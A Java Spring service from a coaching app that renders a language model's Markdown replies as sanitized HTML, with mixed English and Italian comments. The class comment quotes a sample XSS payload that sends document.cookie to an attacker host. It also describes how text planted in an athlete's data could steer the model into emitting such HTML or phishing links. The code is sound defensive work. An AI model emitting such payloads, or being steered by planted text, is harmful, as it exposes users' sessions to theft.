package app.myono.service;

import org.commonmark.parser.Parser;
import org.commonmark.renderer.html.HtmlRenderer;
import org.owasp.html.HtmlPolicyBuilder;
import org.owasp.html.PolicyFactory;
import org.springframework.stereotype.Service;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Turns the coach's Markdown answer into HTML that is safe to put on the page (spec §7.8).
 *
 * <p>This is the step most often missing from applications built on language models, and the
 * consequence is concrete: a model can be talked into emitting
 * {@code <img src=x onerror="fetch('https://attacker/'+document.cookie)">}, and the text it is
 * repeating may well have arrived inside the athlete's own data. Rendered as raw HTML, that runs
 * with the signed-in user's privileges.
 *
 * <p>Two steps, in this order:
 * <ol>
 *   <li>Markdown is converted to HTML <em>server-side</em>. Doing it in the browser would mean
 *       shipping the model's raw output to the client and trusting a JavaScript library with it.
 *   <li>The result passes an allow-list sanitizer. Anything not explicitly permitted — script
 *       tags, event handlers, styles, iframes — is removed, whatever the model produced.
 * </ol>
 *
 * <p>Links are deliberately <b>not</b> allowed: a coaching answer has no reason to contain one,
 * and a clickable link chosen by a model that can be influenced through the athlete's own notes is
 * a phishing vector. They survive as plain text.
 *
 * <p>The Content-Security-Policy remains the second line of defence, not the first.
 */
@Service
public class CoachReplyRenderer {

    /**
     * What the coach is allowed to emit: enough to write a readable answer, nothing that can act.
     */
    private static final PolicyFactory SAFE_HTML = new HtmlPolicyBuilder()
            .allowElements("p", "br", "em", "strong", "code", "pre", "blockquote",
                    "ul", "ol", "li", "h4", "h5", "h6", "table", "thead", "tbody", "tr", "th", "td")
            // No attributes at all: without them there is no href, no src, no onerror, no style.
            .toFactory();

    private final Parser markdownParser = Parser.builder().build();
    private final HtmlRenderer htmlRenderer = HtmlRenderer.builder().build();

    /**
     * Renders one reply.
     *
     * <p>The method the rest of the application depends on for the promise in this class's name:
     * everything written to a page with {@code th:utext} — the advice under every dashboard box, the
     * chat, the workout tracker's comments — passes through here first, and nothing else may produce
     * a value for those fields.
     *
     * @param markdown the model's raw answer; treated as hostile input regardless of its source
     * @return HTML containing only permitted elements, safe for {@code th:utext}
     */
    public String toSafeHtml(String markdown) {
        if (markdown == null || markdown.isBlank()) {
            return "";
        }
        String html = htmlRenderer.render(markdownParser.parse(headingsOnTheirOwn(withoutStrandedHeadingMarks(markdown))));
        return headingsMarked(SAFE_HTML.sanitize(html));
    }

    /** Un grassetto in testa a un paragrafo o a una voce, seguito da altro testo, e i due punti che può avere dopo. */
    private static final java.util.regex.Pattern LEADING_BOLD = java.util.regex.Pattern.compile(
            "<(p|li)><strong>([^<]+?)</strong>(\\s*:)?(?!\\s*</(?:p|li)>)");

    /**
     * I titoletti del coach (03/11, Luca: «Le parole e frasi importanti è quello che dovrebbero essere un titoletto del testo,
     * in grassetto, e verifica che tutti abbiano i : come il primo sennò non si capisce»): il grassetto in testa a un paragrafo
     * o a una voce, seguito da altro testo, prende la classe {@code coach-head} - il peso dei titoli, mentre il resto del
     * grassetto resta al peso del testo (31/10) - e i due punti, dentro, una volta sola. Dopo il filtro, sull'HTML già sicuro:
     * la classe la scrive il server, e il filtro continua a non lasciare passare nessun attributo del modello.
     */
    static String headingsMarked(String html) {
        return LEADING_BOLD.matcher(html).replaceAll(found -> {
            String text = found.group(2).strip();
            boolean closed = text.endsWith(":") || text.endsWith(".") || text.endsWith("?") || text.endsWith("!");
            return java.util.regex.Matcher.quoteReplacement("<" + found.group(1) + "><strong class=\"coach-head\">" + text
                    + (closed ? "" : ":") + "</strong>");
        });
    }

    /** A line of text, then a line that opens with a bold label: the break between them, where a blank line belongs. */
    private static final Pattern HEADING_AFTER_A_LINE = Pattern.compile(
            "(?m)(^(?![ \\t]*(?:[-*+][ \\t]|\\d+[.)][ \\t]|[>|#]))[ \\t]*\\S.*)\\n(?=[ \\t]*\\*\\*[^*\\n]+\\*\\*)");

    /**
     * A bold label at the start of a line, right under a line of text, starts a paragraph of its own (18/12, Luca on «Myono
     * dice»: «È scritto male»). With one line break the two points were one paragraph, and the second label stayed in the
     * middle of it, at the weight of the text and without its colon. A list item keeps its line.
     */
    static String headingsOnTheirOwn(String markdown) {
        return HEADING_AFTER_A_LINE.matcher(markdown).replaceAll("$1\n\n");
    }

    /**
     * I cancelletti di un titolo dentro al grassetto, tolti.
     *
     * <p>Il modello scrive a volte un titolo dentro a un elenco numerato e in grassetto - «4. **####
     * Come proteggerti**» - e il markdown lo rende com'e' scritto: dentro al grassetto «####» non e' un
     * titolo, e sullo schermo restano i quattro cancelletti (Luca, 01/10, cerchiato in chat). Si toglie
     * solo il segno in testa a un grassetto, che non e' mai testo voluto; un titolo vero, a inizio riga,
     * resta un titolo.
     */
    static String withoutStrandedHeadingMarks(String markdown) {
        return markdown.replaceAll("(\\*\\*|__)[ \\t]*#{1,6}[ \\t]+", "$1");
    }

    /**
     * The same text with the markup taken back off, for putting one answer inside another prompt
     * and for the one line of it the dashboard prints.
     *
     * <p>Used when a box is told what the other boxes have already advised today, so the five
     * sections read as one plan. The model has no use for the tags and paying for them is paying
     * for nothing; a static method because it is a string transformation and belongs to nothing.
     *
     * <p><b>What comes back is text, not HTML, and it must be rendered with {@code th:text}.</b>
     * The entities are decoded, so the result can contain a literal {@code <} — as a character in a
     * sentence, since every tag was removed first. Both callers today escape it: the dashboard
     * through {@code th:text}, and the prompt builder because a prompt is not a document. Anything
     * putting this through {@code th:utext} would be reintroducing the hole the sanitiser closes.
     */
    public static String toPlainText(String html) {
        if (html == null) {
            return "";
        }
        String stripped = html.replaceAll("<[^>]+>", " ").replaceAll("\\s+", " ").strip();
        return unescape(stripped);
    }

    /** Dove finisce una frase: un punto, un punto di domanda o esclamativo, seguiti da uno spazio o dalla fine. */
    private static final Pattern SENTENCE_END = Pattern.compile("[.!?…](?=\\s|$)");

    /**
     * Una risposta com'è salvata, come testo che una voce può leggere (25/11, la chat vocale in prova): senza segni,
     * e al più {@code most} caratteri tagliati alla fine di una frase, con {@code andTheRest} in coda quando qualcosa
     * resta fuori («Il resto lo trovi scritto in chat.»).
     *
     * <p>Il prompt di un turno a voce chiede due-quattro frasi ({@code CoachPrompt.SPOKEN}), ma il testo può essere quello
     * del server - un rifiuto fisso, una risposta riscritta - o un modello che non ha obbedito: una tabella o un elenco di
     * venti voci letti ad alta voce sono minuti in cui il microfono è chiuso e l'atleta non può dire niente. Una tabella e
     * un blocco di codice non si leggono affatto: se ne va il contenuto, non solo i segni.
     *
     * <p>Come {@link #toPlainText}: quello che torna è testo, e in una pagina va scritto con l'escape ({@code th:attr},
     * {@code th:text}), mai con {@code th:utext}.
     *
     * @param html la risposta resa da {@link #toSafeHtml}
     */
    public static String toSpokenText(String html, int most, String andTheRest) {
        if (html == null || html.isBlank()) {
            return "";
        }
        String heard = toPlainText(html
                .replaceAll("(?s)<table.*?</table>", " ")
                .replaceAll("(?s)<pre.*?</pre>", " ")
                // La fine di un titolo, di una voce o di un paragrafo è una pausa: senza, «Come proteggerti Ritmo facile».
                .replaceAll("</(h[1-6]|li|p)>", ". ")
                // Una tabella scritta con le barre resta testo in un paragrafo (il markdown della chat non la disegna): le
                // sue righe, quelle che cominciano e finiscono con una barra, se ne vanno intere.
                .replaceAll("(?m)^(?:<[^>]+>)*[ \\t]*\\|.*\\|[ \\t]*(?:\\.[ \\t]*)?$", " "))
                .replaceAll("\\s+([.,;:!?])", "$1")
                .replaceAll("([.!?:;,])\\s*\\.", "$1")
                .replaceAll("\\s+", " ").strip();
        if (heard.length() <= most) {
            return heard;
        }
        // Le fini di frase si cercano nel testo intero e si tiene l'ultima che ci sta: cercate nei primi caratteri soltanto,
        // il punto di «5.20» rimasto in fondo al taglio passava per la fine di una frase.
        Matcher end = SENTENCE_END.matcher(heard);
        int cut = -1;
        while (end.find() && end.end() <= most) {
            cut = end.end();
        }
        // Senza una frase intera nei primi caratteri si taglia all'ultima parola: mai a metà di una.
        String kept = heard.substring(0, most);
        kept = cut > 0 ? heard.substring(0, cut) : kept.substring(0, Math.max(kept.lastIndexOf(' '), 0)).strip() + ".";
        return andTheRest == null || andTheRest.isBlank() ? kept : kept + " " + andTheRest;
    }

    /**
     * Turns the entities back into the characters they stand for.
     *
     * <p>Stripping the tags is not enough. The sanitiser escapes an apostrophe to {@code &#39;}
     * because it is producing HTML, and what comes out of here is not HTML — it is text, and it is
     * rendered with {@code th:text}, which escapes the ampersand a second time. So the dashboard
     * showed the coach saying "Ecco un&amp;#39;analisi", and the same string went into the next
     * prompt with the same rubbish in it. Measured on the live card, not theorised.
     *
     * <p>{@code &amp;amp;} last, and that ordering is the whole correctness of it: doing it first
     * would turn {@code &amp;amp;lt;} into {@code &lt;} and hand a tag back to a caller who has just
     * been promised there are none.
     *
     * <p>E i codici numerici, prima di {@code &amp;amp;} per la stessa ragione (02/12): il filtro scrive le emoji e le lettere
     * accentate come {@code &#x1f44b;} o {@code &#249;}, e la notifica su iPhone mostrava il codice al posto dell'emoji.
     */
    private static String unescape(String text) {
        return numeric(text)
                .replace("&#39;", "'")
                .replace("&apos;", "'")
                .replace("&quot;", "\"")
                .replace("&nbsp;", " ")
                .replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&amp;", "&");
    }

    /** Un codice numerico, decimale o esadecimale. */
    private static final java.util.regex.Pattern NUMERIC_ENTITY =
            java.util.regex.Pattern.compile("&#(?:[xX]([0-9a-fA-F]{1,6})|([0-9]{1,7}));");

    /** I codici numerici come caratteri; uno che non è un carattere valido resta com'è. */
    private static String numeric(String text) {
        if (text.indexOf("&#") < 0) {
            return text;
        }
        Matcher found = NUMERIC_ENTITY.matcher(text);
        StringBuilder out = new StringBuilder(text.length());
        while (found.find()) {
            int code = found.group(1) != null ? Integer.parseInt(found.group(1), 16) : Integer.parseInt(found.group(2));
            String decoded = Character.isValidCodePoint(code) && code != 0 ? new String(Character.toChars(code)) : found.group();
            found.appendReplacement(out, Matcher.quoteReplacement(decoded));
        }
        found.appendTail(out);
        return out.toString();
    }
}
